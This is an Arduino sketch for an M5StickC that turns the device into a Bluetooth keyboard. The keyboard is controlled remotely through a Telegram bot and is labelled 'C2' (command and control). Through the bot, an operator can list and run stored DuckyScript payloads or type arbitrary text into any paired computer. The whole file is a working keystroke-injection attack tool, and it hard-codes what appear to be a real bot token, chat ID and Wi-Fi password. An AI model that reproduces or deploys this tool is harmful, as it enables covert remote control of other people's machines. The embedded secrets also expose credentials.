#include <M5StickC.h>
#include <BleKeyboard.h>
#include <WiFi.h>
#include <WiFiClientSecure.h>
#include <UniversalTelegramBot.h>
#include <SPIFFS.h>
#include <time.h>

const char* ssid = "M5stick";
const char* password = "12345678";
const char* botToken = "9183232829:AAEHKSbykIE0YODvKVMZEJIz1aS7fIGAq1I";
const String chatId = "6372925425";

const unsigned long wifiTimeoutMs = 15000;
const unsigned long ntpTimeoutMs = 15000;
const unsigned long wifiRetryIntervalMs = 10000;
const int botRequestDelay = 1000;

WiFiClientSecure secured_client;
UniversalTelegramBot bot(botToken, secured_client);
BleKeyboard bleKeyboard("M5 Keyboard", "Sam", 100);

unsigned long lastTimeBotRan = 0;
unsigned long lastWifiAttempt = 0;
bool timeSynced = false;

void drawStatus(const String& line2, const String& line3 = "") {
    M5.Lcd.fillScreen(BLACK);
    M5.Lcd.setCursor(0, 10);
    M5.Lcd.println("C2 M5StickC");
    M5.Lcd.println(line2);
    if (line3.length() > 0) {
        M5.Lcd.println(line3);
    }
}

bool sendTelegramMsg(const String& msg) {
    if (WiFi.status() != WL_CONNECTED) {
        Serial.println("[TG] Skip send: WiFi disconnected");
        return false;
    }

    bool ok = bot.sendMessage(chatId, msg, "");
    if (ok) {
        Serial.println("[TG] Sent OK: " + msg);
    } else {
        char errBuf[160] = {0};
        int errCode = secured_client.lastError(errBuf, sizeof(errBuf));
        Serial.printf("[TG] Send FAILED (lastError=%d: %s)\n", errCode, errBuf);
    }
    return ok;
}

bool syncTimeNTP(unsigned long timeoutMs) {
    configTime(0, 0, "pool.ntp.org", "time.nist.gov");
    Serial.println("[NTP] Syncing...");
    drawStatus("WiFi OK", "NTP sync...");

    time_t now = time(nullptr);
    unsigned long start = millis();
    while (now < 1700000000 && (millis() - start) < timeoutMs) {
        delay(500);
        Serial.print(".");
        now = time(nullptr);
    }
    Serial.println();

    if (now >= 1700000000) {
        struct tm timeinfo;
        gmtime_r(&now, &timeinfo);
        char buf[32];
        strftime(buf, sizeof(buf), "%Y-%m-%d %H:%M:%S UTC", &timeinfo);
        Serial.printf("[NTP] Synced: %s\n", buf);
        timeSynced = true;
        drawStatus("WiFi OK", "NTP OK");
        return true;
    }

    Serial.println("[NTP] Sync timeout");
    timeSynced = false;
    drawStatus("WiFi OK", "NTP FAIL");
    return false;
}

bool connectWiFi(unsigned long timeoutMs) {
    WiFi.mode(WIFI_STA);
    WiFi.begin(ssid, password);
    lastWifiAttempt = millis();
    Serial.printf("[WiFi] Connecting to '%s'...\n", ssid);
    drawStatus("WiFi...", ssid);

    unsigned long start = millis();
    while (WiFi.status() != WL_CONNECTED && (millis() - start) < timeoutMs) {
        delay(500);
        Serial.print(".");
    }
    Serial.println();

    if (WiFi.status() == WL_CONNECTED) {
        Serial.print("[WiFi] Connected, IP: ");
        Serial.println(WiFi.localIP());
        drawStatus("WiFi OK", WiFi.localIP().toString());
        return true;
    }

    Serial.printf("[WiFi] Timeout after %lu ms (status=%d)\n", timeoutMs, WiFi.status());
    drawStatus("WiFi FAIL", "Retry later");
    return false;
}

void executeDuckyScript(File script) {
    while (script.available()) {
        String line = script.readStringUntil('\n');
        line.trim();
        if (line.length() == 0 || line.startsWith("REM")) continue;

        if (line.startsWith("STRING ")) {
            bleKeyboard.print(line.substring(7));
        } else if (line.startsWith("DELAY ")) {
            delay(line.substring(6).toInt());
        } else if (line == "ENTER") {
            bleKeyboard.write(KEY_RETURN);
        } else if (line.startsWith("GUI ") && line.length() > 4) {
            bleKeyboard.press(KEY_LEFT_GUI);
            bleKeyboard.press(line.charAt(4));
            bleKeyboard.releaseAll();
        }
        delay(100);
    }
}

void handleNewMessages(int numNewMessages) {
    for (int i = 0; i < numNewMessages; i++) {
        String chat_id = String(bot.messages[i].chat_id);
        if (chat_id != chatId) {
            Serial.println("[TG] Ignored unauthorized chat_id: " + chat_id);
            continue;
        }

        String text = bot.messages[i].text;
        Serial.println("[TG] Cmd: " + text);

        if (text == "/scripts") {
            File root = SPIFFS.open("/");
            File file = root.openNextFile();
            String list = "Available scripts:\n";
            bool foundAny = false;
            while (file) {
                foundAny = true;
                String name = String(file.name());
                if (name.startsWith("/")) name = name.substring(1);
                list += "/run_" + name + "\n";
                file = root.openNextFile();
            }
            if (!foundAny) list += "(none)";
            sendTelegramMsg(list);
        } else if (text.startsWith("/run_")) {
            String filename = text.substring(5);
            if (!filename.startsWith("/")) filename = "/" + filename;
            File script = SPIFFS.open(filename, "r");
            if (script) {
                sendTelegramMsg("Executing " + filename + "...");
                executeDuckyScript(script);
                script.close();
                sendTelegramMsg("Finished.");
            } else {
                sendTelegramMsg("File not found: " + filename);
            }
        } else if (text.startsWith("/type ")) {
            if (!bleKeyboard.isConnected()) {
                Serial.println("[BLE] Keyboard not connected");
                sendTelegramMsg("BLE keyboard not connected.");
            } else {
                bleKeyboard.print(text.substring(6));
                sendTelegramMsg("Typed.");
            }
        } else if (text == "/status") {
            String st = "IP: " + WiFi.localIP().toString() +
                        "\nNTP: " + String(timeSynced ? "OK" : "FAIL") +
                        "\nBLE: " + String(bleKeyboard.isConnected() ? "CONNECTED" : "DISCONNECTED") +
                        "\nHeap: " + String(ESP.getFreeHeap());
            sendTelegramMsg(st);
        }
    }
}

void setupNetworkAndBot() {
    if (connectWiFi(wifiTimeoutMs)) {
        syncTimeNTP(ntpTimeoutMs);
        secured_client.setCACert(TELEGRAM_CERTIFICATE_ROOT);
        sendTelegramMsg("C2 ONLINE. Commands: /scripts, /type <text>, /status");
    }
}

void setup() {
    M5.begin();
    Serial.begin(115200);
    delay(200);
    Serial.println("\n[INIT] C2 starting...");

    M5.Lcd.setRotation(3);
    M5.Lcd.setTextSize(1);
    drawStatus("Init...");

    if (!SPIFFS.begin(true)) {
        Serial.println("[FS] SPIFFS Mount Failed");
        drawStatus("SPIFFS FAIL");
    } else {
        Serial.println("[FS] SPIFFS OK");
    }

    bleKeyboard.begin();
    Serial.println("[BLE] BleKeyboard started");

    setupNetworkAndBot();
}

void loop() {
    M5.update();

    if (WiFi.status() != WL_CONNECTED) {
        if (millis() - lastWifiAttempt > wifiRetryIntervalMs) {
            Serial.println("[WiFi] Disconnected, retrying...");
            if (connectWiFi(wifiTimeoutMs)) {
                if (!timeSynced) {
                    syncTimeNTP(ntpTimeoutMs);
                }
                secured_client.setCACert(TELEGRAM_CERTIFICATE_ROOT);
                sendTelegramMsg("C2 RECONNECTED.");
            }
        }
        return;
    }

    if (millis() - lastTimeBotRan > botRequestDelay) {
        int numNewMessages = bot.getUpdates(bot.last_message_received + 1);
        while (numNewMessages) {
            handleNewMessages(numNewMessages);
            numNewMessages = bot.getUpdates(bot.last_message_received + 1);
        }
        lastTimeBotRan = millis();
    }
}
